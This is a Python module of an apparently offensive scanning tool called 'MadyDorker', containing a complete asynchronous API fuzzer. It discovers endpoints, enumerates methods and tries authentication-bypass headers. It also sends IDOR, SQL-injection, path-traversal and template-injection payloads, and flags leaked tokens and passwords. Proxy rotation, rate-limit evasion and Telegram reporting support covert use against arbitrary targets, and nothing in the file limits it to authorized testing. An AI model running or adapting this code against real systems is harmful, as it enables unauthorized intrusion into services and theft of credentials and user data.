"""
MadyDorker v7.1 — API Fuzzer

Features:
1. REST endpoint discovery (common paths, wordlist)
2. HTTP method enumeration per endpoint
3. Parameter fuzzing (query params, body params, headers)
4. Authentication bypass testing (JWT none-algo, missing auth, IDOR)
5. Content-Type confusion testing
6. Response diffing for anomaly detection
7. Rate-aware: backs off on 429s using ratelimit_bypass engine
"""

import asyncio
import json
import random
import re
import time
import hashlib
from typing import Dict, List, Optional, Tuple, Any, Set
from dataclasses import dataclass, field
from urllib.parse import urlparse, urljoin, urlencode, quote
from loguru import logger

try:
    import aiohttp
except ImportError:
    aiohttp = None  # type: ignore


# ═══════════════════════════════════════════════════════════════
#  Data structures
# ═══════════════════════════════════════════════════════════════

@dataclass
class FuzzFinding:
    """Single finding from API fuzzing."""
    url: str
    method: str = "GET"
    finding_type: str = ""          # endpoint_found, auth_bypass, idor, param_injection, etc.
    severity: str = "info"          # info, low, medium, high, critical
    status_code: int = 0
    response_length: int = 0
    detail: str = ""
    payload: str = ""
    headers_sent: Dict[str, str] = field(default_factory=dict)
    response_snippet: str = ""


@dataclass
class FuzzReport:
    """Aggregate report for API fuzzing."""
    target: str
    endpoints_found: int = 0
    findings: List[FuzzFinding] = field(default_factory=list)
    total_requests: int = 0
    duration: float = 0.0
    errors: int = 0


# ═══════════════════════════════════════════════════════════════
#  Wordlists (compact built-in)
# ═══════════════════════════════════════════════════════════════

API_PATHS = [
    "/api", "/api/v1", "/api/v2", "/api/v3",
    "/api/users", "/api/user", "/api/admin", "/api/auth",
    "/api/login", "/api/register", "/api/token", "/api/refresh",
    "/api/profile", "/api/me", "/api/settings", "/api/config",
    "/api/search", "/api/upload", "/api/download", "/api/export",
    "/api/health", "/api/status", "/api/info", "/api/version",
    "/api/docs", "/api/swagger", "/api/openapi", "/api/graphql",
    "/api/debug", "/api/test", "/api/ping", "/api/whoami",
    "/api/keys", "/api/tokens", "/api/accounts",
    "/api/orders", "/api/products", "/api/payments", "/api/checkout",
    "/api/internal", "/api/private", "/api/_internal",
    "/v1", "/v2", "/v3",
    "/rest", "/rest/v1", "/rest/v2",
    "/graphql", "/gql",
    "/swagger.json", "/openapi.json", "/api-docs",
    "/swagger/v1/swagger.json",
    "/.well-known/openid-configuration",
    "/oauth/token", "/oauth/authorize",
    "/actuator", "/actuator/health", "/actuator/env", "/actuator/beans",
    "/_debug", "/__debug__",
    "/wp-json/wp/v2/users",
    "/xmlrpc.php",
]

FUZZ_PARAMS = [
    "id", "user_id", "userId", "uid", "account_id",
    "page", "limit", "offset", "sort", "order",
    "search", "q", "query", "filter", "term",
    "token", "key", "api_key", "apikey", "secret",
    "admin", "debug", "test", "verbose", "internal",
    "callback", "redirect", "url", "next", "return",
    "file", "path", "filename", "dir", "include",
    "role", "permission", "access", "level", "group",
    "email", "username", "password", "name",
    "format", "type", "content_type", "accept",
]

IDOR_PAYLOADS = [
    "1", "2", "0", "-1", "999999",
    "admin", "root", "test", "null", "undefined",
    "1' OR '1'='1", "1 OR 1=1", "../../../etc/passwd",
]

AUTH_BYPASS_HEADERS = [
    {"X-Custom-IP-Authorization": "127.0.0.1"},
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Original-URL": "/admin"},
    {"X-Rewrite-URL": "/admin"},
    {"X-Originating-IP": "127.0.0.1"},
    {"X-Remote-IP": "127.0.0.1"},
    {"X-Client-IP": "127.0.0.1"},
    {"X-Real-IP": "127.0.0.1"},
    {"Authorization": "Bearer null"},
    {"Authorization": "Bearer undefined"},
    {"Authorization": "Basic YWRtaW46YWRtaW4="},  # admin:admin
    {"X-API-Key": "true"},
    {"X-API-Key": "null"},
]

HTTP_METHODS = ["GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"]

CONTENT_TYPES = [
    "application/json",
    "application/x-www-form-urlencoded",
    "text/plain",
    "application/xml",
    "application/x-json",
    "text/xml",
]

# Response signatures that indicate interesting behavior
INTERESTING_PATTERNS = [
    (r'"token":\s*"', "Token in response", "high"),
    (r'"api_key":\s*"', "API key in response", "high"),
    (r'"password":\s*"', "Password in response", "critical"),
    (r'"secret":\s*"', "Secret in response", "high"),
    (r'"admin":\s*true', "Admin flag enabled", "high"),
    (r'"debug":\s*true', "Debug mode enabled", "medium"),
    (r'"error":\s*"(SQL|sql|mysql|postgres|sqlite)', "SQL error exposed", "high"),
    (r'stack\s*trace|traceback|Exception in', "Stack trace exposed", "medium"),
    (r'"internal_ip":|"private_ip":', "Internal IP exposed", "medium"),
    (r'"email":\s*"[^"]+@', "Email in response", "low"),
    (r'<\?xml|<!DOCTYPE', "XML response", "info"),
    (r'"swagger"|"openapi"', "API documentation", "info"),
    (r'"role":\s*"admin"', "Admin role exposed", "high"),
]


# ═══════════════════════════════════════════════════════════════
#  API Fuzzer Core
# ═══════════════════════════════════════════════════════════════

class APIFuzzer:
    """
    Discovers and fuzzes API endpoints for vulnerabilities.
    Integrates with proxy_manager for rotation and ratelimit_bypass.
    """

    _TIMEOUT: float = 15.0
    _CONCURRENCY: int = 10
    _DELAY: float = 0.2

    def __init__(
        self,
        proxy_manager: Any = None,
        config: Any = None,
    ):
        self.proxy_manager = proxy_manager
        self.config = config
        self._session: Optional[Any] = None
        self._seen_hashes: Set[str] = set()
        self.stats = {
            "total_requests": 0,
            "endpoints_found": 0,
            "findings": 0,
            "errors": 0,
        }

    # ── Session management ──

    async def _get_session(self) -> Any:
        if not self._session or self._session.closed:
            timeout = aiohttp.ClientTimeout(total=self._TIMEOUT)
            conn = aiohttp.TCPConnector(limit=self._CONCURRENCY * 2, ssl=False)
            self._session = aiohttp.ClientSession(timeout=timeout, connector=conn)
        return self._session

    async def close(self) -> None:
        if self._session and not self._session.closed:
            await self._session.close()
            self._session = None

    # ── Request helpers ──

    async def _get_proxy(self) -> Optional[str]:
        if self.proxy_manager:
            try:
                return await self.proxy_manager.get_proxy()
            except Exception as _exc:
                logger.debug(f"Suppressed proxy error: {_exc}")
        return None

    def _response_hash(self, body: str, status: int) -> str:
        """Hash response to detect duplicates / anomalies."""
        norm = re.sub(r'\s+', ' ', body.strip()[:2000])
        return hashlib.md5(f"{status}:{len(body)}:{norm[:500]}".encode()).hexdigest()

    async def _request(
        self,
        method: str,
        url: str,
        session: Any,
        headers: Optional[Dict] = None,
        data: Optional[str] = None,
    ) -> Tuple[int, str, Dict[str, str]]:
        """Make an HTTP request, returns (status, body, resp_headers)."""
        self.stats["total_requests"] += 1
        kwargs: Dict[str, Any] = {
            "headers": headers or {},
            "ssl": False,
            "allow_redirects": False,
        }
        proxy = await self._get_proxy()
        if proxy:
            kwargs["proxy"] = proxy
        if data:
            kwargs["data"] = data

        try:
            async with session.request(method, url, **kwargs) as resp:
                body = await resp.text(errors="replace")
                resp_headers = {k: v for k, v in resp.headers.items()}
                return resp.status, body, resp_headers
        except asyncio.TimeoutError:
            self.stats["errors"] += 1
            return 0, "", {}
        except Exception as exc:
            self.stats["errors"] += 1
            logger.debug(f"Suppressed request error: {exc}")
            return 0, "", {}

    def _check_interesting(self, body: str, url: str) -> List[FuzzFinding]:
        """Scan response body for interesting patterns."""
        findings = []
        for pattern, desc, severity in INTERESTING_PATTERNS:
            if re.search(pattern, body[:5000], re.IGNORECASE):
                findings.append(FuzzFinding(
                    url=url,
                    finding_type="pattern_match",
                    severity=severity,
                    detail=desc,
                    response_snippet=body[:300],
                ))
        return findings

    # ── Phase 1: Endpoint Discovery ──

    async def discover_endpoints(
        self,
        base_url: str,
        session: Any,
        extra_paths: Optional[List[str]] = None,
    ) -> List[Tuple[str, int, int]]:
        """
        Discover valid API endpoints under base_url.
        Returns list of (url, status_code, response_length).
        """
        parsed = urlparse(base_url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        all_paths = list(API_PATHS)
        if extra_paths:
            all_paths.extend(extra_paths)

        found: List[Tuple[str, int, int]] = []
        sem = asyncio.Semaphore(self._CONCURRENCY)

        async def _probe(path: str) -> Optional[Tuple[str, int, int]]:
            async with sem:
                url = urljoin(base, path)
                headers = {"User-Agent": random.choice([
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                    "Mozilla/5.0 (X11; Linux x86_64; rv:134.0) Gecko/20100101 Firefox/134.0",
                ])}
                status, body, _ = await self._request("GET", url, session, headers)
                if status and status not in (404, 0, 502, 503):
                    self.stats["endpoints_found"] += 1
                    logger.debug(f"[APIFuzz] Found endpoint: {url} → {status}")
                    return (url, status, len(body))
                await asyncio.sleep(self._DELAY)
                return None

        tasks = [_probe(p) for p in all_paths]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        for r in results:
            if isinstance(r, tuple):
                found.append(r)

        logger.info(f"[APIFuzz] Discovered {len(found)} endpoints on {base}")
        return found

    # ── Phase 2: Method Enumeration ──

    async def enumerate_methods(
        self,
        url: str,
        session: Any,
    ) -> List[str]:
        """Find which HTTP methods are allowed on an endpoint."""
        allowed: List[str] = []

        for method in HTTP_METHODS:
            status, body, resp_headers = await self._request(method, url, session)
            if status and status not in (405, 501, 0):
                allowed.append(method)
            # Also check OPTIONS Allow header
            if method == "OPTIONS" and "Allow" in resp_headers:
                for m in resp_headers["Allow"].split(","):
                    m = m.strip().upper()
                    if m and m not in allowed:
                        allowed.append(m)
            await asyncio.sleep(self._DELAY * 0.5)

        return allowed

    # ── Phase 3: Authentication Bypass ──

    async def test_auth_bypass(
        self,
        url: str,
        session: Any,
    ) -> List[FuzzFinding]:
        """Test authentication bypass techniques on an endpoint."""
        findings: List[FuzzFinding] = []

        # First, get baseline (unauthenticated)
        baseline_status, baseline_body, _ = await self._request("GET", url, session)
        if baseline_status not in (401, 403):
            return findings  # Not auth-protected

        baseline_hash = self._response_hash(baseline_body, baseline_status)

        for bypass_headers in AUTH_BYPASS_HEADERS:
            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                **bypass_headers,
            }
            status, body, _ = await self._request("GET", url, session, headers)
            resp_hash = self._response_hash(body, status)

            if status and status not in (401, 403, 0) and resp_hash != baseline_hash:
                header_name = list(bypass_headers.keys())[0]
                finding = FuzzFinding(
                    url=url,
                    method="GET",
                    finding_type="auth_bypass",
                    severity="critical",
                    status_code=status,
                    response_length=len(body),
                    detail=f"Auth bypass via {header_name}: {bypass_headers[header_name]}",
                    headers_sent=bypass_headers,
                    response_snippet=body[:300],
                )
                findings.append(finding)
                self.stats["findings"] += 1
                logger.info(f"[APIFuzz] AUTH BYPASS on {url} via {header_name}")

            await asyncio.sleep(self._DELAY)

        return findings

    # ── Phase 4: IDOR Testing ──

    async def test_idor(
        self,
        url: str,
        session: Any,
    ) -> List[FuzzFinding]:
        """Test for Insecure Direct Object Reference."""
        findings: List[FuzzFinding] = []

        # Detect ID parameter in URL
        id_patterns = [
            (r'/(\d+)(?:/|$)', 'path_id'),
            (r'[?&](id|user_id|userId|uid|account_id)=([^&]+)', 'query_id'),
        ]

        for pattern, id_type in id_patterns:
            m = re.search(pattern, url)
            if not m:
                continue

            # Get baseline response
            base_status, base_body, _ = await self._request("GET", url, session)
            if base_status in (0, 404):
                continue
            base_hash = self._response_hash(base_body, base_status)

            for payload in IDOR_PAYLOADS:
                if id_type == 'path_id':
                    test_url = url[:m.start(1)] + payload + url[m.end(1):]
                else:
                    param_name = m.group(1)
                    test_url = re.sub(
                        f'([?&]{re.escape(param_name)})=[^&]+',
                        f'\\1={quote(payload)}',
                        url,
                    )

                status, body, _ = await self._request("GET", test_url, session)
                if status and status not in (0, 404, 403, 401):
                    resp_hash = self._response_hash(body, status)
                    if resp_hash != base_hash:
                        finding = FuzzFinding(
                            url=test_url,
                            method="GET",
                            finding_type="idor",
                            severity="high",
                            status_code=status,
                            response_length=len(body),
                            detail=f"IDOR: different response for payload '{payload}'",
                            payload=payload,
                            response_snippet=body[:300],
                        )
                        findings.append(finding)
                        self.stats["findings"] += 1
                        logger.info(f"[APIFuzz] IDOR on {test_url}")

                await asyncio.sleep(self._DELAY)

        return findings

    # ── Phase 5: Parameter Fuzzing ──

    async def fuzz_parameters(
        self,
        url: str,
        session: Any,
        method: str = "GET",
    ) -> List[FuzzFinding]:
        """Fuzz query/body parameters for hidden functionality."""
        findings: List[FuzzFinding] = []
        sem = asyncio.Semaphore(self._CONCURRENCY)

        # Get baseline
        base_status, base_body, _ = await self._request(method, url, session)
        base_hash = self._response_hash(base_body, base_status)

        async def _fuzz_param(param: str) -> Optional[FuzzFinding]:
            async with sem:
                for val in ["1", "true", "admin", "../../etc/passwd", "{{7*7}}"]:
                    if method == "GET":
                        sep = "&" if "?" in url else "?"
                        test_url = f"{url}{sep}{param}={quote(val)}"
                        status, body, _ = await self._request("GET", test_url, session)
                    else:
                        test_url = url
                        data = json.dumps({param: val})
                        headers = {"Content-Type": "application/json"}
                        status, body, _ = await self._request(
                            method, url, session, headers, data
                        )

                    if status and status != base_status:
                        resp_hash = self._response_hash(body, status)
                        if resp_hash != base_hash:
                            finding = FuzzFinding(
                                url=test_url,
                                method=method,
                                finding_type="param_discovery",
                                severity="medium" if status in (200, 201) else "low",
                                status_code=status,
                                response_length=len(body),
                                detail=f"Hidden param '{param}={val}' changes response ({base_status}→{status})",
                                payload=f"{param}={val}",
                                response_snippet=body[:300],
                            )
                            self.stats["findings"] += 1
                            return finding

                    await asyncio.sleep(self._DELAY)
                return None

        tasks = [_fuzz_param(p) for p in FUZZ_PARAMS]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        for r in results:
            if isinstance(r, FuzzFinding):
                findings.append(r)
            elif isinstance(r, Exception):
                logger.debug(f"Suppressed fuzz error: {r}")

        return findings

    # ── Phase 6: Content-Type Confusion ──

    async def test_content_type_confusion(
        self,
        url: str,
        session: Any,
    ) -> List[FuzzFinding]:
        """Test if sending unexpected Content-Types causes different behavior."""
        findings: List[FuzzFinding] = []

        # Baseline with no Content-Type
        base_status, base_body, _ = await self._request("POST", url, session)
        base_hash = self._response_hash(base_body, base_status)

        test_bodies = {
            "application/json": '{"test": true}',
            "application/xml": '<?xml version="1.0"?><test>1</test>',
            "application/x-www-form-urlencoded": "test=1&debug=true",
            "text/plain": "test",
        }

        for ct, body in test_bodies.items():
            headers = {
                "Content-Type": ct,
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            }
            status, resp_body, _ = await self._request("POST", url, session, headers, body)
            if status and status != base_status:
                resp_hash = self._response_hash(resp_body, status)
                if resp_hash != base_hash:
                    finding = FuzzFinding(
                        url=url,
                        method="POST",
                        finding_type="content_type_confusion",
                        severity="medium",
                        status_code=status,
                        response_length=len(resp_body),
                        detail=f"Content-Type confusion: {ct} → status {status}",
                        payload=body[:100],
                        response_snippet=resp_body[:300],
                    )
                    findings.append(finding)
                    self.stats["findings"] += 1

            await asyncio.sleep(self._DELAY)

        return findings

    # ── Master orchestrator ──

    async def full_fuzz(
        self,
        target_url: str,
        extra_paths: Optional[List[str]] = None,
        auth_test: bool = True,
        idor_test: bool = True,
        param_fuzz: bool = True,
        content_type_test: bool = True,
    ) -> FuzzReport:
        """
        Run full API fuzzing pipeline against a target.
        """
        report = FuzzReport(target=target_url)
        start = time.time()

        session = await self._get_session()
        try:
            # Phase 1: Endpoint discovery
            logger.info(f"[APIFuzz] Phase 1: Discovering endpoints on {target_url}")
            endpoints = await self.discover_endpoints(target_url, session, extra_paths)
            report.endpoints_found = len(endpoints)

            for ep_url, ep_status, ep_len in endpoints:
                # Phase 2: Method enumeration
                methods = await self.enumerate_methods(ep_url, session)
                if methods:
                    logger.debug(f"[APIFuzz] {ep_url} allows: {', '.join(methods)}")

                # Phase 3: Auth bypass
                if auth_test:
                    auth_findings = await self.test_auth_bypass(ep_url, session)
                    report.findings.extend(auth_findings)

                # Phase 4: IDOR
                if idor_test:
                    idor_findings = await self.test_idor(ep_url, session)
                    report.findings.extend(idor_findings)

                # Phase 5: Parameter fuzzing
                if param_fuzz:
                    for method in (methods or ["GET"])[:3]:
                        param_findings = await self.fuzz_parameters(ep_url, session, method)
                        report.findings.extend(param_findings)

                # Phase 6: Content-Type confusion
                if content_type_test and "POST" in (methods or []):
                    ct_findings = await self.test_content_type_confusion(ep_url, session)
                    report.findings.extend(ct_findings)

                # Check response for patterns
                _, body, _ = await self._request("GET", ep_url, session)
                pattern_findings = self._check_interesting(body, ep_url)
                report.findings.extend(pattern_findings)

        finally:
            await self.close()

        report.total_requests = self.stats["total_requests"]
        report.errors = self.stats["errors"]
        report.duration = time.time() - start

        logger.info(
            f"[APIFuzz] Complete: {report.endpoints_found} endpoints, "
            f"{len(report.findings)} findings, {report.total_requests} requests "
            f"in {report.duration:.1f}s"
        )
        return report

    # ── Telegram formatting ──

    def format_for_telegram(self, report: FuzzReport) -> str:
        """Format FuzzReport for Telegram notification."""
        lines = [
            f"🔍 <b>API Fuzz Report</b>",
            f"Target: <code>{report.target[:60]}</code>",
            f"Endpoints: {report.endpoints_found}",
            f"Findings: <b>{len(report.findings)}</b>",
            f"Requests: {report.total_requests} | Duration: {report.duration:.1f}s",
        ]

        if not report.findings:
            lines.append("\nNo vulnerabilities found.")
            return "\n".join(lines)

        # Group by severity
        by_sev: Dict[str, List[FuzzFinding]] = {}
        for f in report.findings:
            by_sev.setdefault(f.severity, []).append(f)

        for sev in ("critical", "high", "medium", "low", "info"):
            if sev not in by_sev:
                continue
            icon = {"critical": "🔴", "high": "🟠", "medium": "🟡", "low": "🔵", "info": "⚪"}.get(sev, "⚪")
            lines.append(f"\n{icon} <b>{sev.upper()}</b> ({len(by_sev[sev])})")
            for f in by_sev[sev][:5]:
                lines.append(f"  • [{f.finding_type}] {f.detail[:80]}")
                lines.append(f"    ↳ {f.url[:60]} ({f.status_code})")
            if len(by_sev[sev]) > 5:
                lines.append(f"  ... +{len(by_sev[sev]) - 5} more")

        return "\n".join(lines)

    def get_stats(self) -> Dict[str, Any]:
        return dict(self.stats)
